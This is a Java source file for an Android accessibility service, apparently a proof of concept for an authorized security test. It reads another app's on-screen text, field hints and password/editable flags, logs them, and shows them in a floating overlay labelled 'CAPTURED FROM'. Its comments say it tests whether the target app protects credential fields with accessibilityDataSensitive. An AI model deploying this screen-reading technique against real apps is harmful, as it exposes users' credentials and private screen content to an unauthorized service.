package dev.tapkit;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.util.ArrayDeque;

/**
 * Servico de acessibilidade usado no teste autorizado.
 *
 * Percorre a arvore da janela ativa do alvo e mostra, numa camada flutuante,
 * exatamente o que um servico comum consegue ler: textos, dicas de campo e se
 * o campo e' de senha. O que aparece nessa camada e' o que o servico enxerga —
 * nada e' inventado.
 *
 * O teste mede se o alvo declara android:accessibilityDataSensitive e mantem
 * os campos de credencial fora da arvore. Sem essa defesa, o conteudo da tela
 * deixa de ser privado para qualquer servico habilitado.
 */
public class A11yService extends AccessibilityService {

    private static final String TAG = "POC-A11Y";
    private static final int LIMITE = 60;

    private String alvo;
    private WindowManager wm;
    private View painel;
    private LinearLayout conteudo;
    private TextView titulo;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        SharedPreferences p = getSharedPreferences(ManagerActivity.PREFS, MODE_PRIVATE);
        alvo = p.getString(ManagerActivity.K_ALVO_PKG, "");
        AccessibilityServiceInfo info = getServiceInfo();
        if (info != null) {
            info.flags |= AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
            setServiceInfo(info);
        }
        Log.i(TAG, "servico conectado; alvo = " + alvo);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent ev) {
        if (ev == null || ev.getPackageName() == null) {
            return;
        }
        String pkg = ev.getPackageName().toString();
        if (alvo == null || alvo.isEmpty() || !alvo.equals(pkg)) {
            return;
        }
        AccessibilityNodeInfo raiz = getRootInActiveWindow();
        if (raiz == null) {
            return;
        }
        StringBuilder sb = new StringBuilder();
        int nos = 0, comTexto = 0, campos = 0;

        ArrayDeque<AccessibilityNodeInfo> fila = new ArrayDeque<>();
        fila.add(raiz);
        while (!fila.isEmpty() && nos < LIMITE) {
            AccessibilityNodeInfo n = fila.poll();
            nos++;
            CharSequence txt = n.getText();
            CharSequence desc = n.getContentDescription();
            // getHintText() existe a partir da API 26
            CharSequence hint = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                    ? n.getHintText() : null;

            boolean sensivel = n.isEditable() || n.isPassword();
            if (txt != null && txt.length() > 0) {
                comTexto++;
                sb.append(sensivel ? "● " : "• ").append(txt).append('\n');
            }
            if (desc != null && desc.length() > 0) {
                sb.append("• ").append(desc).append('\n');
            }
            if (hint != null && hint.length() > 0) {
                sb.append("• ").append(hint).append('\n');
            }
            if (sensivel) {
                campos++;
                sb.append("   campo: editavel=").append(n.isEditable())
                  .append(" senha=").append(n.isPassword()).append('\n');
            }
            for (int i = 0; i < n.getChildCount(); i++) {
                AccessibilityNodeInfo f = n.getChild(i);
                if (f != null) {
                    fila.add(f);
                }
            }
        }
        sb.append('\n').append(nos).append(" nodes · ")
          .append(comTexto).append(" readable · ")
          .append(campos).append(" fields");

        final String corpo = sb.toString();
        new Handler(Looper.getMainLooper()).post(() -> mostrar(pkg, corpo));
        Log.i(TAG, "janela=" + ev.getClassName() + "\n" + corpo);
    }

    private void mostrar(String pkg, String corpo) {
        if (wm == null) {
            wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        }
        if (painel == null) {
            LinearLayout raiz = new LinearLayout(this);
            raiz.setOrientation(LinearLayout.VERTICAL);
            raiz.setPadding(dp(18), dp(16), dp(18), dp(16));

            titulo = new TextView(this);
            titulo.setTextColor(Color.parseColor("#FF8A5B"));
            titulo.setTextSize(12);
            raiz.addView(titulo);

            ScrollView sc = new ScrollView(this);
            conteudo = new LinearLayout(this);
            conteudo.setOrientation(LinearLayout.VERTICAL);
            sc.addView(conteudo);
            raiz.addView(sc, new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, dp(240)));

            int tipo = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                    ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                    : WindowManager.LayoutParams.TYPE_PHONE;
            WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.MATCH_PARENT,
                    WindowManager.LayoutParams.WRAP_CONTENT,
                    tipo,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                            | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE,
                    PixelFormat.TRANSLUCENT);
            lp.gravity = Gravity.BOTTOM;

            android.graphics.drawable.GradientDrawable g =
                    new android.graphics.drawable.GradientDrawable();
            g.setColor(0xE60C1119);
            g.setCornerRadius(dp(14));
            g.setStroke(dp(1), 0xFF2A323F);
            raiz.setBackground(g);

            painel = raiz;
            try {
                wm.addView(painel, lp);
            } catch (Exception e) {
                Log.e(TAG, "nao foi possivel exibir o painel: " + e);
                painel = null;
                return;
            }
        }

        titulo.setTextSize(12);
        titulo.setText("CAPTURED FROM " + pkg + "  \u00b7  by TAP KIT");
        conteudo.removeAllViews();
        for (String linha : corpo.split("\n")) {
            if (linha.trim().isEmpty()) {
                continue;
            }
            TextView tv = new TextView(this);
            tv.setText(linha);
            tv.setTextSize(11);
            tv.setTypeface(android.graphics.Typeface.MONOSPACE);
            // campo sensivel lectura fica em vermelho: e' o que o ataque obtem
            if (linha.startsWith("\u25CF") || linha.startsWith("   campo")) {
                tv.setTextColor(0xFFFF6B6B);
            } else if (linha.startsWith("WHAT") || linha.contains("nodes \u00b7")) {
                tv.setTextColor(0xFFEA5F2A);
            } else {
                tv.setTextColor(Color.WHITE);
            }
            conteudo.addView(tv);
        }
    }

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    public void onDestroy() {
        if (painel != null && wm != null) {
            try {
                wm.removeView(painel);
            } catch (Exception ignored) {
            }
        }
        super.onDestroy();
    }
}
